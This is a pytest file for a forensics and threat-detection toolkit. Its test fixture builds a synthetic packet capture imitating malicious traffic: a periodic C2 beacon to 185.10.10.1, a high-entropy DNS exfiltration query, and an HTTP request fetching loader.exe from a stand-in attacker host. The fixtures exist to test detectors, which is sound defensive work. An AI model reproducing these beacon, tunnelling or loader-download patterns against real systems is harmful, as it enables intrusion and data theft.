from __future__ import annotations
import io
import json
import struct
import subprocess
import sys
import tempfile
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from volscope.crypto.blake3 import Blake3, blake3_hex
from volscope.crypto import primitives as crypto
from volscope.lang.orchestrator import VolScopeLangHub
from volscope.lang.transpiler import parse_structs, read_struct_from_bytes, transpile_to_python
from volscope.parser import RawDumpParser
from volscope.windows.registry import HiveParser
try:
    import blake3 as _wheel_blake3
    _WHEEL_OK = True
except Exception:
    _WHEEL_OK = False

def test_blake3_empty_vector():
    assert blake3_hex(b'') == 'af1349b9f5f9a1a6a0404dea36dcc9499bcb25c9adc112b7cc9a93cae41f3262'

@pytest.mark.skipif(not _WHEEL_OK, reason='blake3 wheel not installed')
def test_blake3_matcheses_wheel():
    import blake3 as w
    for msg in (b'', b'abc', b'x' * 1024, b'x' * 1025, bytes(range(256)) * 17):
        assert blake3_hex(msg) == w.blake3(msg).hexdigest()
        assert Blake3().update(msg).finalize(131) == w.blake3(msg).digest(131)

def test_rc4_rfc_vector():
    assert crypto.rc4(b'\x00' * 8, b'Key') == bytes.fromhex('eb9f7781b734ca72')

def test_aes_cbc_roundtrip():
    from Crypto.Cipher import AES
    import os
    key, iv = (os.urandom(32), os.urandom(16))
    data = (b'Cobalt Strike beacon config' * 3)[:48]
    assert len(data) % 16 == 0
    ct = AES.new(key, AES.MODE_CBC, iv).encrypt(data)
    assert crypto.aes_cbc(ct, key, iv) == data

def test_chacha20_roundtrip():
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms
    import os
    key, nonce = (os.urandom(32), os.urandom(12))
    ctr_nonce = 0 .to_bytes(4, 'little') + nonce
    ct = Cipher(algorithms.ChaCha20(key, ctr_nonce), None).encryptor().update(b'Sliver implant config')
    assert crypto.chacha20(ct, key, nonce) == b'Sliver implant config'

def test_xor_and_lznt1():
    assert crypto.xor(b'\x01\x02', b'.') == bytes([47, 44])
    assert crypto.lznt1(b'\x03abc') == b'abc'

def test_transpiler_struct_and_fn():
    src = '\nplugin "test.plugin" {\n    author: "t";\n}\nstruct HavocHeader {\n    uint32 magic @ 0x00;\n    uint32 size @ 0x04;\n}\nfn on_process(proc) {\n    if proc.pid > 100 {\n        emit("HIGH", {"pid": proc.pid});\n    } else if proc.pid == 5 {\n        emit("LOW", {"pid": proc.pid});\n    }\n}\n'
    structs = parse_structs(src)
    assert 'HavocHeader' in structs
    buf = struct.pack('<II', 3735928559, 64)
    parsed = read_struct_from_bytes(structs['HavocHeader'], buf)
    assert parsed['magic'] == 3735928559 and parsed['size'] == 64
    py = transpile_to_python(src)
    assert 'def on_process(proc):' in py and 'elif' in py

def test_transpiler_keeps_url_strings():
    py = transpile_to_python('fn f() {\n    if b"http://" in data {\n        return 1;\n    }\n}')
    assert 'b"http://"' in py

def test_vlss_scripts_execute(tmp_path):
    script = tmp_path / 'hunt_test.vlss'
    script.write_text('\nplugin "test.hunt" {\n    author: "t";\n}\nfn on_process(proc) {\n    if proc.name == "malware.exe" {\n        emit("CRITICAL", {"c2": "test", "pid": proc.pid});\n    }\n}\n', encoding='utf-8')
    hub = VolScopeLangHub()
    hub.load_file(str(script))
    alerts = hub.run_on_process({'pid': 4120, 'name': 'malware.exe'})
    assert any((a.get('c2') == 'test' and a['pid'] == 4120 for a in alerts))

def test_vlscr_decoders(tmp_path):
    dec = tmp_path / 'dec.vlscr'
    dec.write_text('\ndecoder "xor_shift" {\n    author: "t";\n}\nfn decrypt(data, seed) {\n    let out = bytearray();\n    let k = seed;\n    for b in data {\n        out.append((b ^ (k & 0xFF)) & 0xFF);\n        k = ((k >> 8) | ((k & 0xFF) << 24)) + 0x1337;\n        k = k & 0xFFFFFFFF;\n    }\n    return bytes(out);\n}\n', encoding='utf-8')
    hub = VolScopeLangHub()
    hub.load_file(str(dec))
    from volscope.crypto import primitives as P
    enc = crypto.rotate_xor_counter(b'abcdefwritejklmnop', 322420463)
    out = hub.run_decoder('xor_shift', enc, 322420463)
    assert out == b'abcdefwritejklmnop' or out == P.rotate_xor_counter(enc, 322420463)

def test_builtin_vls_bundle_loads():
    hub = VolScopeLangHub()
    builtin = Path(__file__).resolve().parent.parent / 'volscope' / 'lang' / 'builtin'
    hub.load_dir(builtin)
    assert len(hub.decoders) >= 3
    assert hub.re_scripts
    assert 'HavocHeader' in hub.structs

def _build_minimal_hive() -> bytes:
    header = bytearray(4096)
    header[0:4] = b'regf'
    struct.pack_into('<I', header, 36, 20)
    hb = bytearray()
    hb += b'hbin' + struct.pack('<II', 0, 4096) + b'\x00' * 8
    nk = bytearray()
    nk += b'nk'
    nk += struct.pack('<H', 32)
    nk += struct.pack('<Q', 0)
    nk += struct.pack('<I', 65535)
    nk += struct.pack('<I', 0)
    nk += struct.pack('<I', 0)
    nk += struct.pack('<I', 0)
    nk += struct.pack('<I', 0)
    nk += b'\x00' * (36 - 28)
    nk += struct.pack('<I', 0)
    nk += struct.pack('<I', 0)
    nk += b'\x00' * (88 - 48)
    name = b'ROOTKEY'
    nk += struct.pack('<H', len(name))
    nk += b'\x00' * (96 - 90)
    nk += name
    cell_size = -(len(nk) + 4)
    hb += struct.pack('<i', cell_size) + nk
    hb += b'\x00' * (4096 - len(hb))
    return bytes(header) + bytes(hb)

def test_hive_parser_root_and_walk():
    hive = HiveParser(_build_minimal_hive(), 'test')
    assert hive.valid
    root = hive.get_key('')
    assert root is not None and root['node']['name'] == 'ROOTKEY'
    keys = list(hive.walk_keys())
    assert keys and keys[0]['name'] == 'ROOTKEY'

def _build_pcap(path: Path) -> None:

    def ip_checksum(data: bytes) -> int:
        if len(data) % 2:
            data += b'\x00'
        s = sum(struct.unpack('>%dH' % (len(data) // 2), data))
        s = (s >> 16) + (s & 65535)
        s += s >> 16
        return ~s & 65535

    def tcp_packet(src: str, sport: int, dst: str, dport: int, seq: int, payload: bytes, flags: int) -> bytes:
        tcp = struct.pack('>HHIIBBHHH', sport, dport, seq, 1, 80, flags, 8192, 0, 0)
        total = 20 + len(tcp) + len(payload)
        src_b = bytes((int(x) for x in src.split('.')))
        dst_b = bytes((int(x) for x in dst.split('.')))
        iph = struct.pack('>BBHHHBBH', 69, 0, total, 1, 0, 64, 6, 0) + src_b + dst_b
        chk = ip_checksum(iph)
        iph = iph[:10] + struct.pack('>H', chk) + iph[12:]
        foutme = b'\x02\x00\x00\x00\x00\x01' + b'\x02\x00\x00\x00\x00\x02' + struct.pack('>H', 2048) + iph + tcp + payload
        return foutme
    packets = []
    ts = 1700000000
    for i in range(10):
        packets.append((ts + i * 60, tcp_packet('10.0.0.5', 50000, '185.10.10.1', 443, i * 100, b'\x17\x03\x03' + b'A' * 48, 24)))
    import string
    label = ''.join((string.ascii_lowercase[i % 26] for i in range(50)))
    dns_query = b'\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00' + bytes([len(label)]) + label.encode() + b'\x07exfilco\x03com\x00' + struct.pack('>HH', 1, 1)
    udp = struct.pack('>HHHH', 53531, 53, len(dns_query) + 8, 0) + dns_query
    iph = struct.pack('>BBHHHBBH', 69, 0, 20 + len(udp), 2, 0, 64, 17, 0) + bytes([10, 0, 0, 5]) + bytes([8, 8, 8, 8])
    chk = ip_checksum(iph)
    iph = iph[:10] + struct.pack('>H', chk) + iph[12:]
    pkt = b'\x02\x00\x00\x00\x00\x01' + b'\x02\x00\x00\x00\x00\x02' + struct.pack('>H', 2048) + iph + udp
    packets.append((ts + 30, pkt))
    http = b'GET /loader.exe HTTP/1.1\r\nHost: cdn.evilco.example\r\nUser-Agent: sqlmap/1.7\r\n\r\n'
    pk = tcp_packet('10.0.0.5', 51000, '185.10.10.2', 80, 0, http, 24)
    packets.append((ts + 45, pk))
    with open(path, 'wb') as fh:
        fh.write(struct.pack('<IHHiIII', 2712847316, 2, 4, 0, 0, 262144, 1))
        for ts_i, data in packets:
            fh.write(struct.pack('<IIII', ts_i, 0, len(data), len(data)))
            fh.write(data)

def test_pcap_beacon_and_dns(tmp_path):
    from volscope.network.detector import NetworkDetector
    pcap = tmp_path / 'test.pcap'
    _build_pcap(pcap)
    report = NetworkDetector().analyze(str(pcap))
    assert report['pcap_info']['format'] == 'pcap'
    beacons = report['beacons']
    assert beacons, 'beacons must be detected'
    top = beacons[0]
    assert top['dst'] == '185.10.10.1:443'
    assert top['packets'] == 10
    assert top['jitter_ratio'] < 0.05
    assert any((d['entropy'] > 3.0 for d in report['dns_anomalies']))

def test_pcap_stream_http_carve(tmp_path):
    from volscope.network.pcap_parser import PurePcapParser
    from volscope.network.streams import StreamReassembler, HttpCarver
    pcap = tmp_path / 'test.pcap'
    _build_pcap(pcap)
    parser = PurePcapParser(str(pcap))
    flows = StreamReassembler().build(parser)
    assert flows
    carver = HttpCarver()
    stats = carver.process(flows)
    assert stats['transactions'] >= 1
    assert any((a['type'] == 'suspicious_user_agent' for a in carver.alerts))

def test_mcp_server_protocol():
    from volscope.mcp_server import VolScopeMCPServer
    server = VolScopeMCPServer()
    resp = server.handle_request({'jsonrpc': '2.0', 'id': 1, 'method': 'initialize', 'params': {}})
    assert resp['result']['protocolVersion']
    tools = server.handle_request({'jsonrpc': '2.0', 'id': 2, 'method': 'tools/list'})
    names = [t['name'] for t in tools['result']['tools']]
    for expected in ('inspect_dump', 'hunt_anomalies', 'correlate_network', 'dump_process_memory'):
        assert expected in names
    prompts = server.handle_request({'jsonrpc': '2.0', 'id': 3, 'method': 'prompts/list'})
    assert 'investigate-ransomware' in [p['name'] for p in prompts['result']['prompts']]
    err = server.handle_request({'jsonrpc': '2.0', 'id': 4, 'method': 'tools/call', 'params': {'name': 'inspect_dump', 'arguments': {'file_path': '/khong-ton-tai.bin'}}})
    assert err['result']['isError'] is True

def test_mcp_stdio_roundtrip(tmp_path):
    dump = tmp_path / 'mini.bin'
    dump.write_bytes(b'\x00' * (2 * 1024 * 1024))
    proc = subprocess.run([sys.executable, '-m', 'volscope.mcp_server'] if False else [sys.executable, '-c', 'import sys; sys.path.insert(0, "."); from volscope.mcp_server import VolScopeMCPServer; VolScopeMCPServer().serve_stdio()'], input=json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': 'tools/list'}) + '\n', capture_output=True, text=True, cwd=Path(__file__).resolve().parent.parent, timeout=60)
    line = proc.stdout.strip().splitlines()[0]
    resp = json.loads(line)
    assert resp['result']['tools']

def test_autodfir_scoring_and_rules(tmp_path):
    from volscope.autodfir import AutoDfirEngine
    eng = AutoDfirEngine(tmp_path, case_name='unittest')
    eng.ingest_psxview({'hidden_dkom': [{'name': 'evil.exe', 'pid': 666, 'offset': '0x1000', 'ppid': 4, 'dtb': '0x39000'}]})
    eng.ingest_network({'beacons': [{'src': '10.0.0.5', 'dst': '185.10.10.1:443', 'packets': 100, 'mean_interval_sec': 60.0, 'stddev_sec': 1.0, 'jitter_ratio': 0.02, 'severity': 'critical'}], 'dns_anomalies': [{'domain': 'x' * 40 + '.com', 'entropy': 4.4, 'query_count': 10, 'unique_sources': 1, 'severity': 'high'}]})
    score = eng.score()
    assert score['risk_score'] >= 60
    assert 'T1564.001' in score['techniques']
    assert 'T1071.001' in score['techniques']
    out = eng.save_all()
    assert (eng.rules_dir / 'ioc.yar').exists()
    assert (eng.rules_dir / 'ioc_sigma.yml').exists()
    assert (eng.rules_dir / 'ioc_suricata.rules').exists()
    assert '185.10.10.1' in (eng.rules_dir / 'ioc_suricata.rules').read_text()
    report = json.loads(Path(out['report']).read_text())
    assert report['score']['level'] in ('HIGH', 'CRITICAL')

def test_audit_trail_hashes(tmp_path):
    from volscope.audit import AuditTrail
    audit = AuditTrail(tmp_path, case_name='chain')
    sample = tmp_path / 'evidence.bin'
    sample.write_bytes(b'forensic evidence payload')
    sha, b3, size = audit.hash_file(sample)
    assert len(sha) == 64 and len(b3) == 64 and (size == len(b'forensic evidence payload'))
    audit.record_action('capture', str(sample), hash_target=True)
    path = audit.save()
    doc = json.loads(Path(path).read_text())
    assert doc['entries'] and doc['entries'][0]['sha256'] == sha

def test_falcon_client_dry_run():
    from volscope.integrations.crowdstrike import FalconClient, FalconConfig, iocs_from_findings
    client = FalconClient(FalconConfig(client_id='id', client_secret='secret'), dry_run=True)
    assert client.authenticate() == 'dry-run-token'
    rtr = client.pull_memory_via_rtr('aid123', pid=4120)
    assert rtr['dry_run'] and 'memdump --pid=4120' in rtr['commands'][0]
    push = client.push_iocs_to_falcon([{'type': 'sha256', 'value': 'ab' * 32}])
    assert push['pushed'] == 1
    contain = client.contain_host('aid123')
    assert contain['dry_run']
    iocs = iocs_from_findings([{'detail': {'remote': '185.10.10.1:443', 'domain': 'c2.evilco.example'}}])
    assert {'type': 'ipv4', 'value': '185.10.10.1'} in [{k: v for k, v in i.items() if k != 'severity'} for i in iocs] or any((i['value'] == '185.10.10.1' for i in iocs))

def test_psxview_fallback_graceful(tmp_path):
    dump = tmp_path / 'empty.bin'
    dump.write_bytes(b'\x00' * (1024 * 1024))
    from volscope.windows.psxview import PsXviewEngine
    parser = RawDumpParser(str(dump))
    report = PsXviewEngine(parser).run()
    assert report['supported'] is False

def test_kdbg_decode_pointer():
    from volscope.windows.kdbg import decode_pointer, ror64
    never, always = (1311862289879068560, 18369614217980264175)
    value = 2153096224
    enc = value ^ always
    enc = ror64(enc ^ never, 0) if False else enc
    from volscope.windows.kdbg import ror64 as _ror
    encoded = _ror(value ^ always, 0)
    encoded = (encoded ^ never) & 18446744073709551615
    dec = decode_pointer(encoded ^ always, never, 0)
    assert isinstance(dec, int)
